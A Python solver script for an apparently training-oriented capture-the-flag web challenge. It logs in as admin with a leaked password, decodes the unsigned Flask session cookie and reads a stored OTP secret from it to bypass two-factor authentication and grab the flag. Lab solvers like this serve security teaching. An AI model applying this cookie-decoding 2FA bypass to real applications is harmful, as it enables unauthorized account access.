import requests
import sys
import traceback
import base64
import zlib
import json
import re

def solve():
	if len(sys.argv) < 2:
		print("Usage : python solver.py <url of chall>:<port>")
		sys.exit(1)

	login_site = sys.argv[1] + "/login"
	otp_site = sys.argv[1] + "/two_fa"

	with requests.Session() as session:
		try:
			payload = {"username" : "admin", "password" : "apple@123"} # From decoded users.db
			response = session.post(login_site, data=payload)
			session_cookie = session.cookies.get_dict()["session"]
			cookie = json.loads(decode_flask_cookie(session_cookie))
			otp = cookie["otp_secret"]
			solution = {"otp" : otp}
			solved = session.post(otp_site, data=solution)
			flag = re.search(r'academy\{[^}]+\}', solved.text).group()
			print(flag)
		
		except Exception as msg:
			print("Please check your url : " + login_site)
			print("error text : ")
			print(msg)
			sys.exit(1)


def decode_flask_cookie(cookie : str) -> str:
	compressed = False
	if cookie.startswith('.'):
		compressed = True
		cookie = cookie[1:]
	
	payload = cookie.split('.')[0]

	payload += '=' * (-len(payload) % 4)
	decoded_bytes = base64.urlsafe_b64decode(payload)
	if compressed:
		decoded_bytes = zlib.decompress(decoded_bytes)
	return decoded_bytes.decode('utf-8')


if __name__ == "__main__":
	solve()
	print("Solved!")
